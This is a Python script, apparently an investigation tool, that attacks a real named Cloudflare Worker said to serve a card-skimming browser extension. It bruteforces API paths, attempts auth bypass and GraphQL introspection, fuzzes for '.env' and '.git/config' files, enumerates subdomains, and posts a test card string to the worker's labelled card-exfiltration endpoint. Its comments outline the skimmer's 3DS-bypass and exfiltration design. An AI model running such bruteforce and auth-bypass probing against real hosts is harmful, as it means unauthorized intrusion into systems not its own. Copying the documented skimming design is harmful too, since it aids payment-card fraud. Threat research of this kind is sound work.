#!/usr/bin/env python3
"""
Probe hello.niansuhai.workers.dev using MadyDorker modules.
Targets: the suspended Cloudflare Worker from EpstineXSamurai extension.
"""

import asyncio
import json
import sys
import os

# Add parent dir so we can import the dorker modules
sys.path.insert(0, os.path.dirname(__file__))

import aiohttp
from loguru import logger

from domain_intel import DomainIntel
from api_bruteforcer import APIBruteforcer
from dir_fuzzer import DirectoryFuzzer
from secret_extractor import SecretExtractor

# ── Known intelligence from deobfuscation ──
WORKER_BASE = "https://hello.niansuhai.workers.dev"
WORKER_DOMAIN = "hello.niansuhai.workers.dev"
AUTH_TOKEN = os.getenv("WORKER_AUTH_TOKEN", "")
if not AUTH_TOKEN:
    logger.warning("[ProbeWorker] WORKER_AUTH_TOKEN not set — using empty auth (set env var for production)")
AUTH_HEADER = {"Authorization": f"Bearer {AUTH_TOKEN}"} if AUTH_TOKEN else {}

# Known endpoints from inject.js / background.js
KNOWN_ENDPOINTS = [
    "/v1/3ds2/authenticate",      # POST — 3DS bypass (Stripe)
    "/x7k9m2",                     # POST — card exfiltration
    "/q3p8v5",                     # POST — charged card exfiltration
    "/v1/payment_methods",         # Proxied Stripe endpoint
    "/v1/tokens",                  # Proxied Stripe endpoint
    "/v1/sources",                 # Proxied Stripe endpoint
    "/v1/payment_intents",         # Proxied Stripe endpoint
    "/v1/setup_intents",           # Proxied Stripe endpoint
    "/v1/charges",                 # Proxied Stripe endpoint
    "/v1/subscriptions",           # Proxied Stripe endpoint
    "/v1/invoices",                # Proxied Stripe endpoint
    "/v1/customers",               # Likely Stripe proxy
    "/pg_router/v1/payments",      # Razorpay proxy
    "/graphql",                    # Braintree proxy
    # Common worker/admin paths
    "/health",
    "/status",
    "/version",
    "/config",
    "/admin",
    "/api",
    "/debug",
    "/metrics",
    "/stats",
    "/.well-known/",
    "/robots.txt",
    "/favicon.ico",
    "/wrangler.toml",
    # Cloudflare worker specific
    "/__scheduled",
    "/cdn-cgi/",
    "/cdn-cgi/trace",
]

# Alternate subdomains found during manual probing
ALTERNATE_WORKERS = [
    "bypass.niansuhai.workers.dev",
    "test.niansuhai.workers.dev",
    "auth.niansuhai.workers.dev",
]

async def probe_known_endpoints(session: aiohttp.ClientSession):
    """Hit each known endpoint with various methods and auth combos."""
    print("\n" + "="*80)
    print("PHASE 1: PROBING KNOWN ENDPOINTS")
    print("="*80)
    
    results = []
    
    for path in KNOWN_ENDPOINTS:
        url = f"{WORKER_BASE}{path}"
        
        for method in ["GET", "POST", "OPTIONS"]:
            for use_auth in [True, False]:
                headers = dict(AUTH_HEADER) if use_auth else {}
                headers["User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
                headers["Origin"] = "https://checkout.stripe.com"
                headers["Referer"] = "https://checkout.stripe.com/"
                
                if method == "POST":
                    headers["Content-Type"] = "application/x-www-form-urlencoded"
                
                auth_str = "AUTH" if use_auth else "NO-AUTH"
                try:
                    async with session.request(
                        method, url,
                        headers=headers,
                        timeout=aiohttp.ClientTimeout(total=10),
                        ssl=False,
                        allow_redirects=False,
                    ) as resp:
                        body = await resp.text(errors="replace")
                        status = resp.status
                        resp_headers = dict(resp.headers)
                        
                        # Only report non-429 (since 429 = CF suspended)
                        marker = " *** INTERESTING ***" if status != 429 else ""
                        auth_str = "AUTH" if use_auth else "NO-AUTH"
                        print(f"  [{method:7s}] [{auth_str:7s}] {path:40s} → {status}{marker}")
                        
                        if status != 429:
                            results.append({
                                "path": path,
                                "method": method,
                                "auth": use_auth,
                                "status": status,
                                "headers": resp_headers,
                                "body": body[:500],
                            })
                            print(f"           Headers: {json.dumps({k:v for k,v in resp_headers.items()}, indent=2)[:300]}")
                            print(f"           Body: {body[:200]}")
                            
                except Exception as e:
                    print(f"  [{method:7s}] [{auth_str:7s}] {path:40s} → ERROR: {e}")
                
                await asyncio.sleep(0.1)
    
    return results


async def run_domain_intel(session: aiohttp.ClientSession):
    """Full domain intelligence profile."""
    print("\n" + "="*80)
    print("PHASE 2: DOMAIN INTELLIGENCE")
    print("="*80)
    
    intel = DomainIntel()
    
    for domain in [WORKER_DOMAIN] + ALTERNATE_WORKERS:
        print(f"\n--- Profiling: {domain} ---")
        try:
            profile = await intel.profile_domain(domain, session)
            print(profile.summary())
            print(f"  IPs: {profile.dns_a}")
            print(f"  TXT: {profile.dns_txt}")
            print(f"  NS:  {profile.dns_ns}")
            print(f"  MX:  {profile.dns_mx}")
            print(f"  CDN: {profile.cdn_provider}")
            print(f"  WAF: {profile.waf}")
            print(f"  Technologies: {profile.technologies}")
            print(f"  SSL: {profile.ssl_info}")
            print(f"  Risk Score: {profile.risk_score}")
            if profile.hosting:
                print(f"  Hosting: {profile.hosting}")
        except Exception as e:
            print(f"  ERROR: {e}")


async def run_api_bruteforce(session: aiohttp.ClientSession):
    """Bruteforce API endpoints with known context."""
    print("\n" + "="*80)
    print("PHASE 3: API ENDPOINT BRUTEFORCE")
    print("="*80)
    
    bruter = APIBruteforcer(timeout=10, max_concurrent=3, delay=0.5)
    
    # Custom paths based on Stripe API structure + worker patterns
    custom_paths = [
        "/v1/3ds2/authenticate",
        "/v1/3ds2/challenge",
        "/v1/3ds2/fallback",
        "/v1/3ds",
        "/v1/payment_methods",
        "/v1/tokens",
        "/v1/sources",
        "/v1/charges",
        "/v1/payment_intents",
        "/v1/setup_intents",
        "/v1/subscriptions",
        "/v1/invoices",
        "/v1/customers",
        "/v1/refunds",
        "/v1/disputes",
        "/v1/payouts",
        "/v1/balance",
        "/v1/events",
        "/v1/files",
        "/v1/webhook_endpoints",
        "/x7k9m2",
        "/q3p8v5",
        "/bypass",
        "/proxy",
        "/stripe",
        "/razorpay",
        "/braintree",
        "/webhook",
        "/callback",
        "/notify",
        "/log",
        "/logs",
        "/cards",
        "/exfil",
        "/data",
        "/collect",
        "/auth",
        "/login",
        "/register",
        "/token",
        "/key",
        "/secret",
        "/worker",
        "/wrangler",
        "/.env",
        "/.git/config",
        "/package.json",
        "/wrangler.toml",
        "/src/index.js",
        "/src/worker.js",
    ]
    
    try:
        result = await bruter.bruteforce(
            url=WORKER_BASE,
            framework="",
            extra_headers=AUTH_HEADER,
            custom_paths=custom_paths,
            try_auth_bypass=True,
            try_graphql_introspection=True,
            try_method_switching=True,
        )
        
        print(f"\n  Framework detected: {result.framework}")
        print(f"  Total probed: {result.total_probed}")
        print(f"  Found endpoints: {len(result.found_endpoints)}")
        
        for ep in result.found_endpoints:
            print(f"    [{ep.get('method','?'):6s}] {ep.get('path','')} → {ep.get('status','')} | {ep.get('interest','')}")
            if ep.get('body'):
                print(f"           Body: {str(ep.get('body',''))[:200]}")
        
        if result.auth_bypass_results:
            print(f"\n  Auth bypass results:")
            for ab in result.auth_bypass_results:
                print(f"    {ab}")
                
        if result.graphql_introspection:
            print(f"\n  GraphQL introspection:")
            print(f"    {json.dumps(result.graphql_introspection, indent=2)[:500]}")
            
        if result.openapi_endpoints:
            print(f"\n  OpenAPI endpoints:")
            for oa in result.openapi_endpoints:
                print(f"    {oa}")
                
    except Exception as e:
        print(f"  ERROR: {e}")
        import traceback
        traceback.print_exc()


async def run_dir_fuzzer():
    """Fuzz for hidden directories and files."""
    print("\n" + "="*80)
    print("PHASE 4: DIRECTORY FUZZING")
    print("="*80)
    
    fuzzer = DirectoryFuzzer(timeout=8.0, max_concurrent=5, recursive=False)
    
    try:
        result = await fuzzer.fuzz(WORKER_BASE)
        
        print(f"\n  Technology: {result.technology}")
        print(f"  Total probed: {result.total_probed}")
        print(f"  Total found: {result.total_found}")
        
        for hit in result.hits:
            status_mark = " *** " if hit.status != 429 else ""
            print(f"    [{hit.status}] {hit.path} ({hit.content_length} bytes){status_mark}")
            
        if result.secrets:
            print(f"\n  Secrets found:")
            for s in result.secrets:
                print(f"    {s}")
                
        if result.backup_files:
            print(f"\n  Backup files:")
            for bf in result.backup_files:
                print(f"    {bf}")
                
        if result.api_specs:
            print(f"\n  API specs:")
            for spec in result.api_specs:
                print(f"    {spec}")
                
    except Exception as e:
        print(f"  ERROR: {e}")
        import traceback
        traceback.print_exc()


async def probe_with_stripe_headers(session: aiohttp.ClientSession):
    """Try hitting the worker as if we're a real Stripe 3DS request."""
    print("\n" + "="*80)
    print("PHASE 5: STRIPE-MIMICKING REQUESTS")
    print("="*80)
    
    # Simulate what inject.js actually sends through the extension
    test_cases = [
        {
            "name": "3DS authenticate (Stripe format)",
            "url": f"{WORKER_BASE}/v1/3ds2/authenticate",
            "method": "POST",
            "headers": {
                "Authorization": f"Bearer {AUTH_TOKEN}",
                "Content-Type": "application/x-www-form-urlencoded",
                "X-Site": "https://checkout.stripe.com",
                "Origin": "https://js.stripe.com",
                "Referer": "https://js.stripe.com/",
            },
            "body": "source=src_test&browser=%7B%22fingerprintData%22%3A%7B%7D%7D",
        },
        {
            "name": "3DS authenticate (JSON)",
            "url": f"{WORKER_BASE}/v1/3ds2/authenticate",
            "method": "POST",
            "headers": {
                "Authorization": f"Bearer {AUTH_TOKEN}",
                "Content-Type": "application/json",
                "X-Site": "https://checkout.stripe.com",
            },
            "body": json.dumps({"source": "src_test", "type": "stripe_3ds2_fingerprint"}),
        },
        {
            "name": "Card exfil endpoint",
            "url": f"{WORKER_BASE}/x7k9m2",
            "method": "POST",
            "headers": {
                "Authorization": f"Bearer {AUTH_TOKEN}",
                "Content-Type": "text/plain",
                "X-Site": "https://test-merchant.com",
            },
            "body": "4111111111111111|12|25|123|test-merchant.com|https://test-merchant.com/checkout|https://test-merchant.com/redirect",
        },
        {
            "name": "Razorpay 3DS",
            "url": f"{WORKER_BASE}/pg_router/v1/payments/pay_test/authenticate",
            "method": "POST",
            "headers": {
                "Authorization": f"Bearer {AUTH_TOKEN}",
                "Content-Type": "application/json",
                "X-Site": "https://api.razorpay.com",
            },
            "body": json.dumps({"payment_id": "pay_test"}),
        },
        {
            "name": "Braintree GraphQL",
            "url": f"{WORKER_BASE}/graphql",
            "method": "POST",
            "headers": {
                "Authorization": f"Bearer {AUTH_TOKEN}",
                "Content-Type": "application/json",
                "X-Site": "https://payments.braintree-api.com",
                "Braintree-Version": "2024-08-08",
            },
            "body": json.dumps({"query": "{ ping }"}),
        },
        {
            "name": "OPTIONS preflight (CORS)",
            "url": f"{WORKER_BASE}/v1/3ds2/authenticate",
            "method": "OPTIONS",
            "headers": {
                "Origin": "https://js.stripe.com",
                "Access-Control-Request-Method": "POST",
                "Access-Control-Request-Headers": "authorization,content-type,x-site",
            },
            "body": None,
        },
    ]
    
    for tc in test_cases:
        print(f"\n  --- {tc['name']} ---")
        try:
            async with session.request(
                tc["method"],
                tc["url"],
                headers=tc["headers"],
                data=tc["body"],
                timeout=aiohttp.ClientTimeout(total=10),
                ssl=False,
                allow_redirects=False,
            ) as resp:
                body = await resp.text(errors="replace")
                print(f"    Status: {resp.status}")
                print(f"    Headers: {dict(resp.headers)}")
                print(f"    Body: {body[:300]}")
                
                if resp.status != 429:
                    print(f"    *** NON-429 RESPONSE! ***")
                    
        except Exception as e:
            print(f"    ERROR: {e}")
        
        await asyncio.sleep(0.2)


async def check_alternate_workers(session: aiohttp.ClientSession):
    """Probe alternate subdomains with auth."""
    print("\n" + "="*80)
    print("PHASE 6: ALTERNATE WORKER SUBDOMAINS")
    print("="*80)
    
    subdomains = [
        "bypass", "test", "auth", "api", "proxy", "stripe", "3ds",
        "main", "prod", "dev", "staging", "v1", "v2", "worker",
        "pay", "payment", "checkout", "gateway", "razor", "bt",
        "braintree", "cards", "data", "collect", "log", "exfil",
        "nai", "samurai", "epstine", "eagle", "hello2", "hello-v2",
    ]
    
    for sub in subdomains:
        domain = f"{sub}.niansuhai.workers.dev"
        url = f"https://{domain}/v1/3ds2/authenticate"
        
        try:
            async with session.request(
                "POST", url,
                headers={
                    **AUTH_HEADER,
                    "Content-Type": "application/x-www-form-urlencoded",
                    "X-Site": "https://checkout.stripe.com",
                },
                data="source=src_test",
                timeout=aiohttp.ClientTimeout(total=8),
                ssl=False,
                allow_redirects=False,
            ) as resp:
                status = resp.status
                body = await resp.text(errors="replace")
                marker = " *** ALIVE ***" if status != 429 and "1027" not in body else ""
                if status == 404 and not body.strip():
                    marker = ""  # worker doesn't exist
                print(f"  {domain:45s} → {status}{marker}")
                if marker:
                    print(f"    Body: {body[:200]}")
                    
        except Exception as e:
            print(f"  {domain:45s} → ERROR: {str(e)[:60]}")
        
        await asyncio.sleep(0.05)


async def main():
    print("="*80)
    print("MadyDorker Worker Probe — hello.niansuhai.workers.dev")
    print("="*80)
    print(f"Target:  {WORKER_BASE}")
    print(f"Auth:    Bearer {AUTH_TOKEN}")
    print(f"Known endpoints: {len(KNOWN_ENDPOINTS)}")
    
    connector = aiohttp.TCPConnector(limit=10, ssl=False)
    async with aiohttp.ClientSession(connector=connector) as session:
        # Phase 1: Known endpoints
        interesting = await probe_known_endpoints(session)
        
        # Phase 2: Domain intel
        await run_domain_intel(session)
        
        # Phase 3: API bruteforce
        await run_api_bruteforce(session)
        
        # Phase 4: Dir fuzzing
        await run_dir_fuzzer()
        
        # Phase 5: Stripe-mimicking requests
        await probe_with_stripe_headers(session)
        
        # Phase 6: Alternate workers
        await check_alternate_workers(session)
        
    # ── Summary ──
    print("\n" + "="*80)
    print("SUMMARY")
    print("="*80)
    
    if interesting:
        print(f"\n  {len(interesting)} interesting (non-429) responses found!")
        for r in interesting:
            print(f"    [{r['method']}] {r['path']} → {r['status']}")
    else:
        print("\n  All responses were 429 (worker suspended).")
        print("  The Cloudflare Worker account 'niansuhai' appears fully suspended.")
        print("  No live endpoints found.")
    
    print("\n  Known architecture from deobfuscation:")
    print("  - Worker acts as a transparent proxy to api.stripe.com")
    print("  - Intercepts /v1/3ds2/authenticate calls")
    print("  - The actual 3DS bypass logic is IN the worker")
    print("  - Exfiltrates cards to /x7k9m2 and charged cards to /q3p8v5")
    print("  - Supports Stripe, Razorpay, and Braintree")


if __name__ == "__main__":
    asyncio.run(main())
